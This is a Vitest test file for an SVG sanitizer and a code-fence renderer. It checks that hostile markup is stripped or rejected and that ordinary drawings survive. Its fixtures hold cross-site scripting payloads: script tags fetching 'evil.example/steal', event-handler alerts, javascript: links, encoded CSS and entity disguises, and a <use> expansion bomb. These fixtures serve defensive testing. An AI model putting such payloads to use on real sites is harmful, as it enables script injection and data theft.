import { describe, expect, it } from "vitest";
import { createElement, type ReactElement } from "react";
import { createCodeFenceRegistry } from "../registry";
import { splitCodeFences } from "../split";
import { createSvgCodeFenceRenderer } from "./renderer";
import { sanitizeSvg, svgPicture, SVG_MAX_BYTES } from "./picture-source";

const svg = (body: string, attributes = 'viewBox="0 0 100 50"') =>
  `<svg ${attributes}>${body}</svg>`;
const clean = (source: string) => sanitizeSvg(source)?.svg ?? null;

describe("a malicious SVG", () => {
  const hostile = `<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"
     viewBox="0 0 100 50" onload="alert(1)">
  <script>fetch("https://evil.example/steal")</script>
  <script xlink:href="https://evil.example/x.js"/>
  <foreignObject><iframe src="https://evil.example/frame"></iframe></foreignObject>
  <style>@import url(https://evil.example/a.css); .a { fill: url(https://evil.example/p.svg#x) }</style>
  <image href="https://evil.example/pixel.png" width="1" height="1"/>
  <image xlink:href="//evil.example/pixel2.png"/>
  <filter id="f"><feImage href="https://evil.example/f.png"/></filter>
  <a href="javascript:alert(2)"><text x="1" y="9">link</text></a>
  <rect width="9" height="9" onclick="alert(3)" style="background:url('https://evil.example/c.png')"/>
  <circle r="4" fill="url(https://evil.example/g.svg#g)"/>
  <set attributeName="href" to="javascript:alert(4)"/>
  <animate attributeName="xlink:href" values="javascript:alert(5)"/>
  <html:img xmlns:html="http://www.w3.org/1999/xhtml" src="https://evil.example/h.png"/>
  <rect id="kept" width="10" height="10" fill="#0a0"/>
</svg>`;
  const out = clean(hostile)!;

  it("still draws its harmless parts", () => {
    expect(out).toContain('<rect id="kept" width="10" height="10" fill="#0a0"/>');
    expect(out).toContain("link</text>");
  });

  it.each([
    ["script elements", /<script/i],
    ["foreignObject", /foreignObject/i],
    ["frames", /iframe/i],
    ["event handlers", /\son\w+=/i],
    ["javascript addresses", /javascript:/i],
    ["outside addresses", /evil\.example/i],
    ["imports", /@import/i],
    ["foreign namespaces", /html:img|xhtml/i],
    ["alerts", /alert\(/i],
  ])("loses its %s", (_name, pattern) => {
    expect(out).not.toMatch(pattern);
  });

  it("is clean in the address that reaches the image too", () => {
    const decoded = decodeURIComponent(svgPicture(hostile)!.uri);
    expect(decoded).not.toMatch(/<script|evil\.example|javascript:|onload/i);
  });
});

describe("disguises", () => {
  it.each([
    ["entity-encoded script address", '<a href="java&#115;cript:alert(1)"><rect/></a>', /alert/],
    ["entity-encoded outside image", '<image href="https&#58;//evil.example/a"/>', /evil/],
    ["CSS escape", '<rect style="fill:\\75rl(https://evil.example/a)"/>', /evil/],
    [
      "CSS comment inside url",
      '<rect style="fill:u/**/rl(https://evil.example/a)"/>',
      /url\(https/,
    ],
    ["image-set", `<style>rect{background:image-set("https://evil.example/a" 1x)}</style>`, /evil/],
    ["CDATA style", "<style><![CDATA[@import 'https://evil.example/a.css';]]></style>", /evil/],
    ["SVG inside a data image", '<image href="data:image/svg+xml;base64,PHN2Zz4="/>', /svg\+xml/],
    ["markup in text", "<text>&lt;script&gt;x&lt;/script&gt;</text>", /<script/],
  ])("%s", (_name, body, pattern) => {
    const out = clean(svg(body));
    expect(out).not.toBeNull();
    expect(out).not.toMatch(pattern);
  });
});

describe("what stays code", () => {
  const bomb = Array.from(
    { length: 9 },
    (_, level) => `<g id="l${level + 1}">${`<use href="#l${level}"/>`.repeat(10)}</g>`,
  ).join("");

  it.each([
    ["a fence that is still streaming", '<svg viewBox="0 0 10 10"><rect width="5"'],
    ["a fence that stopped at a child's end", '<svg viewBox="0 0 10 10"><text>hi</text>'],
    ["plain text", "not a drawing"],
    ["another root element", "<html><svg></svg></html>"],
    ["mismatched tags", "<svg><g></svg>"],
    ["an unquoted attribute", "<svg width=10></svg>"],
    ["an unknown entity", "<svg><text>&nbsp;</text></svg>"],
    ["declared entities", '<!DOCTYPE svg [<!ENTITY a "aaaa">]><svg><text>&a;</text></svg>'],
    ["two roots", "<svg></svg><svg></svg>"],
    ["a <use> bomb", svg(`<defs><rect id="l0"/>${bomb}</defs><use href="#l9"/>`)],
    ["a <use> cycle", svg('<g id="a"><use href="#b"/></g><g id="b"><use href="#a"/></g>')],
    ["very deep nesting", svg("<g>".repeat(600) + "</g>".repeat(600))],
    ["a huge drawing", svg(`<desc>${"x".repeat(SVG_MAX_BYTES)}</desc>`)],
  ])("%s", (_name, source) => {
    expect(sanitizeSvg(source)).toBeNull();
  });
});

describe("ordinary drawings", () => {
  it("keeps gradients, markers, local references and styles", () => {
    const body =
      '<defs><linearGradient id="g"><stop offset="0" stop-color="#f00"/></linearGradient>' +
      '<marker id="m"><path d="M0 0L5 5"/></marker><symbol id="s"><circle r="3"/></symbol></defs>' +
      '<style>.b{stroke:#333}</style><rect class="b" fill="url(#g)"/>' +
      '<line marker-end="url(#m)" x2="9"/><use href="#s"/><use xlink:href="#s"/>';
    expect(clean(svg(body))).toBe(
      `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 100 50">${body}</svg>`,
    );
  });

  it("keeps an embedded bitmap", () => {
    expect(clean(svg('<image href="data:image/png;base64,iVBORw0KGgo="/>'))).toContain(
      "data:image/png;base64,iVBORw0KGgo=",
    );
  });

  it("accepts a declaration, comments, a plain doctype and a missing xmlns", () => {
    const source =
      '<?xml version="1.0"?>\n<!-- hi -->\n<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "svg11.dtd">\n<svg viewBox="0 0 4 2"><rect/></svg>\n<!-- end -->';
    expect(clean(source)).toContain('xmlns="http://www.w3.org/2000/svg"');
  });

  it.each([
    ['viewBox="0 0 400 200"', 400, 200],
    ['width="120" height="80"', 120, 80],
    ['width="100" viewBox="0 0 400 200"', 100, 50],
    ['height="100px" viewBox="0,0,400,200"', 200, 100],
    ['width="100%"', 300, 150],
  ])("measures %s", (attributes, width, height) => {
    expect(sanitizeSvg(svg("<rect/>", attributes))).toMatchObject({ width, height });
  });

  it("adds a viewBox so a fixed-size drawing scales down on a phone", () => {
    expect(clean(svg("<rect/>", 'width="900" height="300"'))).toContain('viewBox="0 0 900 300"');
  });
});

describe("the phone renderer's split", () => {
  const registry = createCodeFenceRegistry([
    createSvgCodeFenceRenderer((code) => createElement("svg", { code })),
    {
      languages: ["mermaid"],
      priority: "builtin",
      render: ({ code }) => createElement("mermaid", { code }),
    },
  ]);
  const split = (markdown: string) =>
    splitCodeFences(markdown, { registry, streaming: false, messagePhase: "complete" });
  const kinds = (markdown: string) =>
    split(markdown).map((part) => (part.kind === "fence" ? part.element.type : part.kind));

  it("takes a drawable svg fence out of the text", () => {
    const source = "Before\n\n```svg\n<svg><rect/></svg>\n```\n\nAfter";
    expect(kinds(source)).toEqual(["markdown", "svg", "markdown"]);
    const drawing = split(source)[1] as { element: ReactElement<{ code: string }> };
    expect(drawing.element.props.code).toBe("<svg><rect/></svg>");
  });

  it("leaves an svg fence that cannot be drawn where it was", () => {
    const source = "- item\n\n  ```svg\n  <svg><rect\n  ```";
    expect(split(source)).toEqual([{ kind: "markdown", key: "markdown:start", source }]);
  });

  it("splits mermaid and svg in one reply", () => {
    const source = "```mermaid\ngraph TD\nA-->B\n```\n\n```SVG\n<svg><rect/></svg>\n```";
    // Blank space between two drawings is not a text view of its own.
    expect(kinds(source)).toEqual(["mermaid", "svg"]);
  });
});
